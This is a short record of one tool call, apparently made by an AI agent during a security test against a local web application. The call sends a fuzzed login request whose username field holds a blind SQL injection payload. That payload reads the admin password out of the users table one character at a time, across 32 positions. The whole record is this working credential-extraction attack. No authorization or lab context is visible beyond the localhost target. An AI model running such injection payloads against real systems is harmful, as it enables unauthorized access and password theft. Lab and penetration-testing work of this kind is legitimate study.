# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":8,"form":{"password":"x12345678","submit":"submit","username":"admin' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),{{params(i)}},1))\u003c58 -- -"},"fuzztag":true,"max-body-size":0,"max-requests":40,"method":"POST","url":"http://127.0.0.1:32938/index.php","variables":{"i":[1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28,29,30,31,32]}},"identifier":"extract_round1_digit_test"}
```

